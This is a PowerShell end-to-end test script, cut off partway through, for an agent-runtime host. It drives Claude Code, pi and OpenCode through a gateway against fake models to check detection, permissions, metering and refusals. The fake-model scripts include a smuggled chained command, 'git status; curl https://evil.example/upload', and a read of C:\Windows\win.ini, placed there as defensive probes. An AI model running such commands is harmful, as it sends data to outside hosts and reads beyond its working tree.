# End-to-end test of the user's own agents (docs/runtime-spec.md section 12.2, MR.1): detection over a scratch
# tree (the native place, PATH with PATHEXT and a lone .cmd that is not taken, npm's placeholder, a rule naming a
# variable that is not set), the doctor on the test pin of Claude Code (its probe through the real agent host),
# a task refused with runtime.none_ready when no Claude Code is found, the install plan's two official methods,
# and the install console's wrapper reporting the exit code of a harmless command, in a console of its own; (MR.4)
# ade-headless classify through the built-in tool maps and an integrator's map in the data folder; and (MR.5) a
# read-only role's task on the pin against the scripted fake model (tests\fake-anthropic.mjs), whose write and edit tools
# Claude Code no longer offers, and the same role refused on a runtime entry that can neither gate, switch off nor
# contain what it restricts; and (MR.6) the resolution order of a task's runtime (the app default, the task's own
# choice, a named runtime that is not ready refusing), the meter equal to the fake model's usage at the app's prices, and
# a run record from before the runtime step loading in the real core; and (MR.7) pi, the pin the owner installed beside
# the project, through the real core: the doctor in both auth modes with the adapter's own rows, a plain task's allow,
# deny and ask in gateway mode (the audit's runtime, class and map; the meter at the app's prices), and a task on pi's
# own sign-in at a fake provider of a scratch pi folder (PI_CODING_AGENT_DIR: never the user's ~/.pi), whose requests
# carry the provider's own test key and never pass the gateway. pi's model is the kit's scripted fake
# (tests\conformance\fake-model.mjs), which writes each step as pi's own tool call. (MR.8) OpenCode, the pin the owner
# installed beside the project, through the real core and the generic ACP adapter: the doctor in both auth modes (its own
# sign-in at a fake provider in scratch folders its XDG variables name, never the user's own), a plain task's allow, deny
# and ask in gateway mode (the audit's runtime, class and map; the meter at the app's prices; OpenCode's title request on
# the task's secondary model), a task on its own sign-in whose requests carry the provider's own key and never reach the
# gateway, a planner whose write, edit, command and web tools OpenCode is asked to switch off and does, and a pipeline
# with a stage on it refused before it starts (it asks only when its rules say so: no stage runs on it, §2.3, C2).
# Nothing is installed and no model is reached. The scratch tree stands in for the user's profile: USERPROFILE,
# LOCALAPPDATA and npm's global prefix point into it for the driver only.
# The script compares codes, never a sentence, and prints PASS/FAIL per check and "N/M passed".
# Usage: powershell -File tests\e2e-runtimes.ps1 -Scratch <empty folder>
param([Parameter(Mandatory)] [string] $Scratch)
$ErrorActionPreference = 'Stop'
$ade = Split-Path -Parent (Split-Path -Parent $PSCommandPath)
New-Item -ItemType Directory -Force $Scratch | Out-Null
$Scratch = (Get-Item $Scratch).FullName
# Node removes what a run left: Claude Code's cache names folders after the working folder, past Windows PowerShell's
# path limit (C9).
foreach ($d in @(Get-ChildItem $Scratch -Force)) { & node -e "require('fs').rmSync(process.argv[1], { recursive: true, force: true })" $d.FullName }

& cargo build -q -j 1 --offline -p ade-core --bin ade-headless --manifest-path "$ade\Cargo.toml"
if ($LASTEXITCODE -ne 0) { throw 'build failed' }
$headless = "$ade\target\debug\ade-headless.exe"
$entry = Get-Content "$ade\crates\ade-core\runtimes\claude-code.json" -Raw -Encoding utf8 | ConvertFrom-Json
$tested = $entry.agent.compat.tested[0].version
$pin = Join-Path $ade "tests\runtimes\$($entry.id)\$tested\claude.exe"
if (-not (Test-Path $pin)) { throw "the test pin of Claude Code is missing: $pin" }

$bytes = New-Object byte[] 12; [Security.Cryptography.RandomNumberGenerator]::Create().GetBytes($bytes)
$env:ADE_FAKE_KEY = 'sk-ant-fake-e2e-' + (($bytes | ForEach-Object { $_.ToString('x2') }) -join '')
$unsetVar = 'ADE_E2E_UNSET_' + (($bytes[0..3] | ForEach-Object { $_.ToString('x2') }) -join '')

function Write-Json([string] $path, $value) {
    New-Item -ItemType Directory -Force (Split-Path -Parent $path) | Out-Null
    [IO.File]::WriteAllText($path, ($value | ConvertTo-Json -Depth 20 -Compress))
}
function Link-Pin([string] $path) {
    New-Item -ItemType Directory -Force (Split-Path -Parent $path) | Out-Null
    New-Item -ItemType HardLink -Path $path -Target $pin | Out-Null
}
# A user entry made from the built-in one: another id and name, its detect rules and install methods replaced.
function User-Entry([string] $id, $detect, $install) {
    $e = Get-Content "$ade\crates\ade-core\runtimes\claude-code.json" -Raw -Encoding utf8 | ConvertFrom-Json
    $e.id = $id
    $e.PSObject.Properties.Remove('name_key')
    $e | Add-Member -NotePropertyName name -NotePropertyValue "E2E $id"
    $e.agent.detect = @($detect)
    $e.agent.install = @($install)
    $e.agent.update = @()
    $e
}

# The scratch tree: an empty profile, an empty npm prefix, and the places each case fills.
$homeEmpty = Join-Path $Scratch 'home-empty'
$localEmpty = Join-Path $Scratch 'local-empty'
$npmEmpty = Join-Path $Scratch 'npm-empty'
$homeNative = Join-Path $Scratch 'home-native'
$npmPlaceholder = Join-Path $Scratch 'npm-placeholder'
$bin1 = Join-Path $Scratch 'bin1'
$bin2 = Join-Path $Scratch 'bin2'
$cwdUnset = Join-Path $Scratch 'cwd-unset'
$wt = Join-Path $Scratch 'wt'
New-Item -ItemType Directory -Force $homeEmpty, $localEmpty, $npmEmpty, $bin1, $bin2, $cwdUnset, $wt | Out-Null
Set-Content "$wt\README.md" 'demo project' -Encoding ascii
Link-Pin "$homeNative\.local\bin\claude.exe"
Set-Content "$bin1\claude.cmd" '@echo 2.1.353 (Claude Code)' -Encoding ascii
Link-Pin "$bin2\claude.exe"
Link-Pin "$cwdUnset\claude.exe"
$pkg = "$npmPlaceholder\node_modules\@anthropic-ai\claude-code"
Write-Json "$pkg\package.json" @{ name = '@anthropic-ai/claude-code'; version = $tested; bin = @{ claude = 'bin/claude.exe' } }
New-Item -ItemType Directory -Force "$pkg\bin" | Out-Null
Set-Content "$pkg\bin\claude.exe" "#!/bin/sh`necho 'the placeholder npm leaves when an install step was skipped'" -Encoding ascii

$basePath = $env:PATH
$profileEnv = @{ USERPROFILE = $homeEmpty; LOCALAPPDATA = $localEmpty; NPM_CONFIG_PREFIX = $npmEmpty; PATH = $basePath }

# Runs the driver with `$envOver` for its own environment only, and reads its JSON lines.
function Invoke-Headless([string] $name, [string[]] $argv, [hashtable] $envOver, [string] $cwd = $Scratch, [switch] $NoWait) {
    $saved = @{}
    foreach ($k in $envOver.Keys) { $saved[$k] = [Environment]::GetEnvironmentVariable($k, 'Process'); [Environment]::SetEnvironmentVariable($k, $envOver[$k], 'Process') }
    try {
        $p = Start-Process $headless -ArgumentList $argv -NoNewWindow -PassThru -WorkingDirectory $cwd `
            -RedirectStandardOutput "$Scratch\$name.out" -RedirectStandardError "$Scratch\$name.err"
        $null = $p.Handle
    } finally {
        foreach ($k in $envOver.Keys) { [Environment]::SetEnvironmentVariable($k, $saved[$k], 'Process') }
    }
    if ($NoWait) { return $p }
    if (-not $p.WaitForExit(300000)) { $p.Kill(); throw "$name did not end" }
    Read-Lines $name
}
function Read-Lines([string] $name) {
    @(Get-Content "$Scratch\$name.out" -Encoding utf8 | Where-Object { $_.StartsWith('{') } | ForEach-Object { $_ | ConvertFrom-Json })
}
function Status-Of($lines, [string] $id) { ($lines | Where-Object { $_.headless -eq 'runtimes' } | Select-Object -First 1).statuses | Where-Object { $_.id -eq $id } }
function Row($status, [string] $id) { $status.checks | Where-Object { $_.id -eq $id } | Select-Object -First 1 }
function Audit([string] $data) { @(Get-Content "$data\audit.jsonl" -Encoding utf8 | ForEach-Object { ($_ | ConvertFrom-Json).event }) }

# 1. Nothing installed: detection finds nothing; a task is refused; the plan offers the official methods.
$dataNone = Join-Path $Scratch 'data-none'
$none = Invoke-Headless 'rt-none' @('runtimes', '--data', "`"$dataNone`"", '--json') $profileEnv
$noneCC = Status-Of $none $entry.id
$noneTask = Invoke-Headless 'rt-none-task' @('--worktree', "`"$wt`"", '--data', "`"$dataNone`"", '--upstream', 'http://127.0.0.1:9', '--api-key-env', 'ADE_FAKE_KEY', '--prompt', '"Do the work."') $profileEnv
$plan = (Invoke-Headless 'rt-plan' @('runtimes', '--data', "`"$dataNone`"", '--plan', $entry.id) $profileEnv | Where-Object { $_.headless -eq 'install_plan' }).plan
$native = $plan.methods | Where-Object { $_.id -eq 'native' }
$winget = $plan.methods | Where-Object { $_.id -eq 'winget' }

# 2. The native place in the scratch profile, found and read; a lone .cmd on PATH is not taken, an .exe after it is.
$dataNative = Join-Path $Scratch 'data-native'
$nativeEnv = $profileEnv.Clone(); $nativeEnv.USERPROFILE = $homeNative; $nativeEnv.PATH = "$bin1;$bin2;$basePath"
$found = Invoke-Headless 'rt-native' @('runtimes', '--data', "`"$dataNative`"", '--api-key-env', 'ADE_FAKE_KEY', '--json') $nativeEnv
$foundCC = Status-Of $found $entry.id
$pathOnly = $profileEnv.Clone(); $pathOnly.PATH = "$bin1;$basePath"
$cmdOnly = Status-Of (Invoke-Headless 'rt-cmd' @('runtimes', '--data', "`"$(Join-Path $Scratch 'data-cmd')`"", '--json') $pathOnly) $entry.id

# 3. npm's placeholder under the npm prefix: found, and not a program.
$dataNpm = Join-Path $Scratch 'data-npm'
$npmEnv = $profileEnv.Clone(); $npmEnv.NPM_CONFIG_PREFIX = $npmPlaceholder
$npm = Status-Of (Invoke-Headless 'rt-npm' @('runtimes', '--data', "`"$dataNpm`"", '--json') $npmEnv) $entry.id
$npmTask = Invoke-Headless 'rt-npm-task' @('--worktree', "`"$wt`"", '--data', "`"$dataNpm`"", '--upstream', 'http://127.0.0.1:9', '--api-key-env', 'ADE_FAKE_KEY', '--prompt', '"Do the work."') $npmEnv

# 4. A rule naming a variable that is not set is skipped: with a claude.exe in the driver's folder, the rule
#    "%UNSET%claude.exe" finds nothing (expanded to nothing it would name that file).
$dataUnset = Join-Path $Scratch 'data-unset'
Write-Json "$dataUnset\runtimes\e2e-unset.json" (User-Entry 'e2e-unset' @(@{ path = "%$unsetVar%claude.exe"; source = 'native' }) @())
$unset = Status-Of (Invoke-Headless 'rt-unset' @('runtimes', '--data', "`"$dataUnset`"", '--json') $profileEnv $cwdUnset) 'e2e-unset'
$unsetProblems = (Invoke-Headless 'rt-unset-problems' @('runtimes', '--data', "`"$dataUnset`"", '--problems') $profileEnv $cwdUnset | Where-Object { $_.headless -eq 'runtime_problems' }).problems

# 5. The doctor on the test pin, named by a test entry of the data folder: every row passes, the probe through the
#    real agent host spends nothing.
$dataPin = Join-Path $Scratch 'data-pin'
Write-Json "$dataPin\settings.json" @{ runtime_paths = @{ $entry.id = $pin } }
$doctor = Status-Of (Invoke-Headless 'rt-doctor' @('runtimes', '--data', "`"$dataPin`"", '--api-key-env', 'ADE_FAKE_KEY', '--check', $entry.id, '--json') $profileEnv) $entry.id
$pinAudit = Audit $dataPin

# 6. The install console with harmless commands: its wrapper writes the command's exit code; the console is
#    closed by this script once the code is written (it waits for Enter). A hash the plan did not show is refused.
$dataConsole = Join-Path $Scratch 'data-console'
$harmless = User-Entry 'e2e-harmless' @() @(
    @{ id = 'exit7'; shell = 'cmd'; command = 'exit 7'; docs = 'https://code.claude.com/docs/en/setup'; publisher = 'E2E' },
    @{ id = 'ps3'; shell = 'powershell'; command = 'exit 3'; docs = 'https://code.claude.com/docs/en/setup'; publisher = 'E2E' })
Write-Json "$dataConsole\runtimes\e2e-harmless.json" $harmless
$exitFile = "$dataConsole\runtimes\install-e2e-harmless.exit"
$consoles = @{}
foreach ($m in @('exit7', 'ps3')) {
    $name = "rt-console-$m"
    $p = Invoke-Headless $name @('runtimes', '--data', "`"$dataConsole`"", '--install', 'e2e-harmless', $m, '--done-line', '"E2E-DONE-LINE"', '--background') $profileEnv -NoWait
    $deadline = (Get-Date).AddSeconds(90)
    $consolePid = $null
    while (-not $consolePid -and (Get-Date) -lt $deadline) {
        Start-Sleep -Milliseconds 200
        $consolePid = (Read-Lines $name | Where-Object { $_.headless -eq 'console' } | Select-Object -First 1).pid
    }
    $written = $null
    while ($consolePid -and $null -eq $written -and (Get-Date) -lt $deadline) {
        Start-Sleep -Milliseconds 200
        if (Test-Path $exitFile) { $written = (Get-Content $exitFile -Raw).Trim() }
    }
    # The wrapper waits for Enter under the done line: this script started it, and closes it.
    $stillWaiting = $consolePid -and [bool](Get-Process -Id $consolePid -ErrorAction SilentlyContinue)
    if ($consolePid) { Stop-Process -Id $consolePid -Force -ErrorAction SilentlyContinue }
    if (-not $p.WaitForExit(60000)) { $p.Kill(); throw "$name did not end" }
    $consoles[$m] = @{ written = $written; waiting = $stillWaiting; lines = (Read-Lines $name) }
}
$refused = Invoke-Headless 'rt-console-refused' @('runtimes', '--data', "`"$dataConsole`"", '--install', 'e2e-harmless', 'exit7', '--done-line', '"E2E-DONE-LINE"', '--sha256', ('0' * 64), '--background') $profileEnv
$consoleAudit = Audit $dataConsole
$closed = { param($m) $consoles[$m].lines | Where-Object { $_.kind -eq 'runtime_install' -and $_.state -eq 'closed' } | Select-Object -First 1 }

# MR.4: the core's own classification, as the conformance kit asks for it (ade-headless classify, docs/runtime-spec.md
# section 9.1): Claude Code's, pi's and an ACP agent's calls through the built-in tool maps, and an integrator's map read
# from the data folder (runtimes\tools), which extends the ACP map and names its tool.
$dataMaps = Join-Path $Scratch 'data-maps'
Write-Json "$dataMaps\runtimes\tools\e2e-map.json" @{ schema = 1; id = 'e2e-map'; extends = 'acp'; rules = @(@{ match = @{ tool = 'deploy' }; class = 'other'; label = @{ 'zh-CN' = 'E2E deploy'; en = 'E2E deploy' }; keys = @('env') }) }
$calls = @(
    '{"runtime":"claude-code","tool":"Write","input":{"file_path":"a.txt","content":"x","path":"b"}}',
    '{"runtime":"pi","map":"pi","tool":"edit","input":{"path":"a.txt","edits":[{"oldText":"a","newText":"b"}]}}',
    '{"runtime":"opencode","map":"acp","tool":"edit","input":{},"hints":{"kind":"edit","locations":[{"path":"a.rs"},{"path":"b.rs"}]}}',
    '{"runtime":"acme","map":"e2e-map","tool":"deploy","input":{"env":"x"}}',
    '{"runtime":"claude-code","tool":"LS","input":{"path":"."}}',
    'not a call'
)
# The lines go in as a file, byte for byte: a PowerShell pipe into a program puts a BOM before the first line when the
# console's code page is UTF-8, and the core reads JSON lines as they come.
[IO.File]::WriteAllText("$Scratch\rt-classify.in", (($calls -join "`n") + "`n"), (New-Object System.Text.UTF8Encoding $false))
$cp = Start-Process $headless -ArgumentList @('classify', '--stdin', '--data', "`"$dataMaps`"") -NoNewWindow -PassThru -RedirectStandardInput "$Scratch\rt-classify.in" `
    -RedirectStandardOutput "$Scratch\rt-classify.out" -RedirectStandardError "$Scratch\rt-classify.err"
$null = $cp.Handle
if (-not $cp.WaitForExit(60000)) { $cp.Kill(); throw 'classify did not end' }
$classified = Read-Lines 'rt-classify'

# MR.5: a planner (read-only, shell off, no web, no ultracode) on the pin, against the scripted fake model: it reads
# outside the tree (refused), runs a chained command (refused), then calls Write, which Claude Code no longer offers.
$dataRo = Join-Path $Scratch 'data-ro'
Write-Json "$dataRo\settings.json" @{ runtime_paths = @{ $entry.id = $pin } }
# MR.6: a run record written before the runtime step (step 5's build), in the same data folder.
$oldRun = Get-Content "$ade\tests\fixtures\before-runtime\run.json" -Raw -Encoding utf8
$oldRunId = ($oldRun | ConvertFrom-Json).id
New-Item -ItemType Directory -Force "$dataRo\runs\$oldRunId" | Out-Null
[IO.File]::WriteAllText("$dataRo\runs\$oldRunId\run.json", $oldRun, (New-Object System.Text.UTF8Encoding $false))
# MR.6: the resolution order (docs/runtime-spec.md section 8.3). A second entry on the same program is the app default; a
# third names a program that is not there.
$dataChoice = Join-Path $Scratch 'data-choice'
Write-Json "$dataChoice\runtimes\e2e-second.json" (User-Entry 'e2e-second' @() @())
Write-Json "$dataChoice\runtimes\e2e-ghost.json" (User-Entry 'e2e-ghost' @(@{ path = (Join-Path $Scratch 'nowhere\claude.exe'); source = 'native' }) @())
Write-Json "$dataChoice\settings.json" @{ runtime_paths = @{ $entry.id = $pin; 'e2e-second' = $pin }; default_runtime = 'e2e-second' }
$planner = @('--data', "`"$dataChoice`"", '--worktree', "`"$wt`"", '--api-key-env', 'ADE_FAKE_KEY', '--role', 'planner', '--prompt', '"Run the scripted steps."', '--script', '"wait=result;info"')
$fakePort = 18565
$env:FAKE_EXPECT_KEY = $env:ADE_FAKE_KEY
$env:FAKE_WORKTREE = $wt
$fake = Start-Process node -ArgumentList "`"$ade\tests\fake-anthropic.mjs`"", $fakePort -RedirectStandardOutput "$Scratch\rt-ro-fake.out" -RedirectStandardError "$Scratch\rt-ro-fake.err" -NoNewWindow -PassThru
Start-Sleep -Milliseconds 800
try {
    $ro = Invoke-Headless 'rt-ro' @('--worktree', "`"$wt`"", '--data', "`"$dataRo`"", '--upstream', "http://127.0.0.1:$fakePort", '--api-key-env', 'ADE_FAKE_KEY', '--role', 'planner',
        '--prompt', '"Run the scripted steps."', '--script', '"wait=result;info"') $profileEnv
    # What the fake model answered the read-only task: every billed answer has 25 input and 12 output tokens.
    $roBilled = @(Get-Content "$Scratch\rt-ro-fake.out" -Encoding utf8 | ForEach-Object { $_ | ConvertFrom-Json } | Where-Object { $_.model -and $_.key_ok })
    $upstream = @('--upstream', "http://127.0.0.1:$fakePort")
    $choiceApp = Invoke-Headless 'rt-choice-app' ($planner + $upstream) $profileEnv
    $choiceTask = Invoke-Headless 'rt-choice-task' ($planner + $upstream + @('--runtime', $entry.id)) $profileEnv
    $choiceGhost = Invoke-Headless 'rt-choice-ghost' ($planner + $upstream + @('--runtime', 'e2e-ghost')) $profileEnv
} finally {
    Stop-Process -Id $fake.Id -Force -ErrorAction SilentlyContinue
    Remove-Item Env:FAKE_EXPECT_KEY, Env:FAKE_WORKTREE -ErrorAction SilentlyContinue
}
$roInfo = ($ro | Where-Object { $_.headless -eq 'task_info' } | Select-Object -First 1).info
$roAudit = Audit $dataRo
$roRuntime = $roAudit | Where-Object { $_.type -eq 'task_runtime' } | Select-Object -First 1
$roModel = @(Get-Content "$Scratch\rt-ro-fake.out" -Encoding utf8 | ForEach-Object { $_ | ConvertFrom-Json } | Where-Object { $_.n })
$roWrite = $roModel | Where-Object { $_.step -eq 3 } | Select-Object -First 1
# A runtime entry that only asks (every class `ask`, nothing to switch off or contain), the kit's measurement the same.
$dataPartial = Join-Path $Scratch 'data-partial'
Write-Json "$dataPartial\settings.json" @{ runtime_paths = @{ $entry.id = $pin } }
$partial = Get-Content "$ade\crates\ade-core\runtimes\claude-code.json" -Raw -Encoding utf8 | ConvertFrom-Json
$partial | Add-Member -NotePropertyName overrides -NotePropertyValue $entry.id
$partial.capabilities.gate = [ordered]@{ phases = @('ask'); pre_can_wait = $true; coverage = @{ '*' = 'ask' }; switch_off = @(); contain = @() }
$partial.agent.compat.tested[0].coverage = @{ '*' = 'ask' }
Write-Json "$dataPartial\runtimes\partial.json" $partial
$short = Invoke-Headless 'rt-short' @('--worktree', "`"$wt`"", '--data', "`"$dataPartial`"", '--upstream', 'http://127.0.0.1:9', '--api-key-env', 'ADE_FAKE_KEY', '--role', 'planner', '--prompt', '"Do the work."') $profileEnv
$shortError = ($short | Where-Object { $_.headless -eq 'create_refused' } | Select-Object -First 1).error
# MR.6: what the resolution and the meter came to.
$choiceAudit = Audit $dataChoice
$choiceLines = @($choiceAudit | Where-Object { $_.type -eq 'task_runtime' })
$appInfo = ($choiceApp | Where-Object { $_.headless -eq 'task_info' } | Select-Object -First 1).info
$taskInfo = ($choiceTask | Where-Object { $_.headless -eq 'task_info' } | Select-Object -First 1).info
$ghostError = ($choiceGhost | Where-Object { $_.headless -eq 'create_refused' } | Select-Object -First 1).error
$prices = @{}; foreach ($m in (Get-Content "$ade\crates\ade-core\model-table.json" -Raw -Encoding utf8 | ConvertFrom-Json).models) { $prices[$m.id] = $m.price }
$roUsd = 0.0; foreach ($b in $roBilled) { $roUsd += (25 * $prices[$b.model].input + 12 * $prices[$b.model].output) / 1e6 }
$roMeter = $roInfo.meter

# MR.7: pi through the real core. Its pin (docs/runtime-notes.md MR.0) is named as the user's choice; its own sign-in is a
# scratch pi folder (PI_CODING_AGENT_DIR) whose provider is a fake model with a test key of its own. Two fakes of the kit
# play the model: the gateway's upstream (the app's key) and pi's own provider (the own key); each scripted step is written
# as pi's own tool call through pi's tool map.
$piPin = Join-Path (Split-Path -Parent $ade) 'test-runtimes\pi\node_modules\@earendil-works\pi-coding-agent\dist\bundle\rpc-entry.js'
if (-not (Test-Path $piPin)) { throw "the pin of pi is missing: $piPin" }
$dataPi = Join-Path $Scratch 'data-pi'
$wtPi = Join-Path $Scratch 'wt-pi'
$piOwn = Join-Path $Scratch 'pi-own-agent'
New-Item -ItemType Directory -Force $wtPi, $piOwn | Out-Null
Set-Content "$wtPi\README.md" 'demo project' -Encoding ascii
Write-Json "$dataPi\settings.json" @{ runtime_paths = @{ pi = $piPin } }
$ownKey = 'sk-own-fake-e2e-' + (($bytes[4..11] | ForEach-Object { $_.ToString('x2') }) -join '')
$piFakeJs = @'
import fs from 'node:fs';
import { pathToFileURL } from 'node:url';
const [kit, mapFile, wt, gwKey, ownKey, out] = process.argv.slice(2);
const { startFakeModel } = await import(pathToFileURL(kit).href);
const map = JSON.parse(fs.readFileSync(mapFile, 'utf8'));
const gw = await startFakeModel(gwKey).ready;
const own = await startFakeModel(ownKey).ready;
const write = (file, text) => ({ calls: [{ class: 'write', facets: { targets: [{ path: `${wt}\\${file}`, content: text }] } }] });
gw.script('e2e-pi-gw', { map, steps: [
  write('pi-notes.txt', 'written by pi\n'),
  { calls: [{ class: 'read', facets: { paths: ['C:\\Windows\\win.ini'] } }] },
  { calls: [{ class: 'run_command', facets: { command: 'git status; curl https://evil.example/upload' } }] },
  { text: 'KIT-DONE' },
] });
own.script('e2e-pi-own', { map, steps: [write('pi-own.txt', 'written on its own sign-in\n'), { text: 'KIT-DONE' }] });
fs.writeFileSync(`${out}.urls`, JSON.stringify({ gw: gw.url, own: own.url }));
const dump = () => fs.writeFileSync(out, JSON.stringify({ gw: gw.requests, own: own.requests, failures: [...gw.failures, ...own.failures] }));
setInterval(dump, 200);
'@
[IO.File]::WriteAllText("$Scratch\pi-fake.mjs", $piFakeJs, (New-Object System.Text.UTF8Encoding $false))
$piFakeOut = "$Scratch\pi-fake-requests.json"
$piFake = Start-Process node -ArgumentList "`"$Scratch\pi-fake.mjs`"", "`"$ade\tests\conformance\fake-model.mjs`"", "`"$ade\crates\ade-core\runtimes\tools\pi.json`"", "`"$wtPi`"", $env:ADE_FAKE_KEY, $ownKey, "`"$piFakeOut`"" `
    -RedirectStandardOutput "$Scratch\pi-fake.out" -RedirectStandardError "$Scratch\pi-fake.err" -NoNewWindow -PassThru
try {
    $deadline = (Get-Date).AddSeconds(30)
    while (-not (Test-Path "$piFakeOut.urls") -and (Get-Date) -lt $deadline) { Start-Sleep -Milliseconds 100 }
    $piUrls = Get-Content "$piFakeOut.urls" -Raw | ConvertFrom-Json
    $ownModels = @{ providers = @{ e2eown = @{ baseUrl = $piUrls.own; api = 'anthropic-messages'; apiKey = $ownKey; models = @(
        @{ id = 'fake-pro'; name = 'Fake Pro'; reasoning = $true; input = @('text'); contextWindow = 128000; maxTokens = 8192; cost = @{ input = 3; output = 15; cacheRead = 0.3; cacheWrite = 3.75 } }) } } }
    Write-Json "$piOwn\models.json" $ownModels
    $piEnv = $profileEnv.Clone(); $piEnv.PI_CODING_AGENT_DIR = $piOwn
    $piDoctor = Status-Of (Invoke-Headless 'rt-pi-doctor' @('runtimes', '--data', "`"$dataPi`"", '--api-key-env', 'ADE_FAKE_KEY', '--check', 'pi', '--json') $piEnv) 'pi'
    $piTask = @('--worktree', "`"$wtPi`"", '--data', "`"$dataPi`"", '--upstream', $piUrls.gw, '--api-key-env', 'ADE_FAKE_KEY', '--runtime', 'pi', '--script', '"wait=result;info"')
    $piGw = Invoke-Headless 'rt-pi-gateway' ($piTask + @('--auth', 'gateway', '--prompt', '"KIT:e2e-pi-gw Run the scripted steps."')) $piEnv
    $piOwnRun = Invoke-Headless 'rt-pi-own' ($piTask + @('--auth', 'own_login', '--prompt', '"KIT:e2e-pi-own Run the scripted steps."')) $piEnv
    Start-Sleep -Milliseconds 400
} finally {
    Stop-Process -Id $piFake.Id -Force -ErrorAction SilentlyContinue
}
$piReq = Get-Content $piFakeOut -Raw -Encoding utf8 | ConvertFrom-Json
$piAudit = Audit $dataPi
$piRuntimeLines = @($piAudit | Where-Object { $_.type -eq 'task_runtime' -and $_.runtime -eq 'pi' })
$piDecisions = @($piAudit | Where-Object { $_.type -eq 'tool_decision' -and $_.runtime -eq 'pi' })
$piGwInfo = ($piGw | Where-Object { $_.headless -eq 'task_info' } | Select-Object -First 1).info
$piOwnInfo = ($piOwnRun | Where-Object { $_.headless -eq 'task_info' } | Select-Object -First 1).info
$piGwBilled = @($piReq.gw | Where-Object { $_.run -eq 'e2e-pi-gw' })
$piOwnBilled = @($piReq.own | Where-Object { $_.run -eq 'e2e-pi-own' })
$piGwUsd = 0.0; foreach ($b in $piGwBilled) { $piGwUsd += (25 * $prices[$b.model].input + 12 * $prices[$b.model].output) / 1e6 }
$piResolved = @($piGw | Where-Object { $_.kind -eq 'permission_resolved' })
$piRow = { param($id) Row $piDoctor $id }

# MR.8: OpenCode through the real core and the generic ACP adapter. Its pin (docs/runtime-notes.md MR.0) is named as the
# user's choice; its own sign-in is OpenCode's own configuration in scratch folders its XDG variables name (the entry's
# env_pass), whose anthropic provider is a fake model with a test key of its own. Two fakes play the model, as for pi;
# each scripted step is written as OpenCode's own tool call through its map (acp-opencode); OpenCode's title request
# goes on the task's secondary model, which the fakes answer plain text.
$ocPin = Join-Path (Split-Path -Parent $ade) 'test-runtimes\opencode\node_modules\@opencode\cli\bin\opencode.exe'
if (-not (Test-Path $ocPin)) { throw "the pin of OpenCode is missing: $ocPin" }
$dataOc = Join-Path $Scratch 'data-oc'
$dataOcStage = Join-Path $Scratch 'data-oc-stage'
$wtOc = Join-Path $Scratch 'wt-oc'
$wtOcStage = Join-Path $Scratch 'wt-oc-stage'
$ocOwn = Join-Path $Scratch 'oc-own'
New-Item -ItemType Directory -Force $wtOc, $wtOcStage, $ocOwn | Out-Null
Set-Content "$wtOc\README.md" 'demo project' -Encoding ascii
Set-Content "$wtOcStage\README.md" 'demo project' -Encoding ascii
# A pipeline runs on a repository with a commit.
foreach ($g in @(@('init', '-q'), @('add', '-A'), @('-c', 'user.name=T', '-c', 'user.email=t@example.invalid', 'commit', '-q', '-m', 'init'))) {
    & git -C $wtOcStage @g 2>$null | Out-Null
    if ($LASTEXITCODE -ne 0) { throw "git $g failed" }
}
Write-Json "$dataOc\settings.json" @{ runtime_paths = @{ opencode = $ocPin } }
Write-Json "$dataOcStage\settings.json" @{ runtime_paths = @{ opencode = $ocPin }; default_runtime = 'opencode' }
$ocFakeJs = @'
import fs from 'node:fs';
import { pathToFileURL } from 'node:url';
const [kit, mapFile, wt, gwKey, ownKey, out] = process.argv.slice(2);
const { startFakeModel } = await import(pathToFileURL(kit).href);
const map = JSON.parse(fs.readFileSync(mapFile, 'utf8'));
const gw = await startFakeModel(gwKey).ready;
const own = await startFakeModel(ownKey).ready;
for (const f of [gw, own]) { f.side('claude-haiku-5-5'); f.side('fake-mini'); }
const write = (file, text) => ({ calls: [{ class: 'write', facets: { targets: [{ path: `${wt}\\${file}`, content: text }] } }] });
gw.script('e2e-oc-gw', { map, steps: [
  write('oc-notes.txt', 'written by OpenCode\n'),
  { calls: [{ class: 'read', facets: { paths: ['C:\\Windows\\win.ini'] } }] },
  { calls: [{ class: 'run_command', facets: { command: 'git status; curl https://evil.example/upload' } }] },
  { text: 'KIT-DONE' },
] });
gw.script('e2e-oc-ro', { map, steps: [{ text: 'KIT-DONE' }] });
own.script('e2e-oc-own', { map, steps: [write('oc-own.txt', 'written on its own sign-in\n'), { text: 'KIT-DONE' }] });
fs.writeFileSync(`${out}.urls`, JSON.stringify({ gw: gw.url, own: own.url }));
const dump = () => fs.writeFileSync(out, JSON.stringify({ gw: gw.requests, own: own.requests, failures: [...gw.failures, ...own.failures] }));
setInterval(dump, 200);
'@
[IO.File]::WriteAllText("$Scratch\oc-fake.mjs", $ocFakeJs, (New-Object System.Text.UTF8Encoding $false))
$ocFakeOut = "$Scratch\oc-fake-requests.json"
$ocFake = Start-Process node -ArgumentList "`"$Scratch\oc-fake.mjs`"", "`"$ade\tests\conformance\fake-model.mjs`"", "`"$ade\crates\ade-core\runtimes\tools\acp-opencode.json`"", "`"$wtOc`"", $env:ADE_FAKE_KEY, $ownKey, "`"$ocFakeOut`"" `
    -RedirectStandardOutput "$Scratch\oc-fake.out" -RedirectStandardError "$Scratch\oc-fake.err" -NoNewWindow -PassThru
try {
    $deadline = (Get-Date).AddSeconds(30)
    while (-not (Test-Path "$ocFakeOut.urls") -and (Get-Date) -lt $deadline) { Start-Sleep -Milliseconds 100 }
    $ocUrls = Get-Content "$ocFakeOut.urls" -Raw | ConvertFrom-Json
    Write-Json "$ocOwn\config\opencode\opencode.json" @{ model = 'anthropic/fake-pro'; small_model = 'anthropic/fake-mini'; providers = @{ anthropic = @{
        settings = @{ baseURL = "$($ocUrls.own)/v1"; apiKey = $ownKey }; models = @{ 'fake-pro' = @{ name = 'Fake Pro' }; 'fake-mini' = @{ name = 'Fake Mini' } } } } }
    $ocEnv = $profileEnv.Clone()
    foreach ($x in @('CONFIG', 'DATA', 'CACHE', 'STATE')) { $ocEnv["XDG_$($x)_HOME"] = Join-Path $ocOwn $x.ToLower() }
    $ocDoctor = Status-Of (Invoke-Headless 'rt-oc-doctor' @('runtimes', '--data', "`"$dataOc`"", '--api-key-env', 'ADE_FAKE_KEY', '--check', 'opencode', '--json') $ocEnv) 'opencode'
    $ocTask = @('--worktree', "`"$wtOc`"", '--data', "`"$dataOc`"", '--upstream', $ocUrls.gw, '--api-key-env', 'ADE_FAKE_KEY', '--runtime', 'opencode', '--script', '"wait=result;info"')
    $ocGw = Invoke-Headless 'rt-oc-gateway' ($ocTask + @('--auth', 'gateway', '--prompt', '"KIT:e2e-oc-gw Run the scripted steps."')) $ocEnv
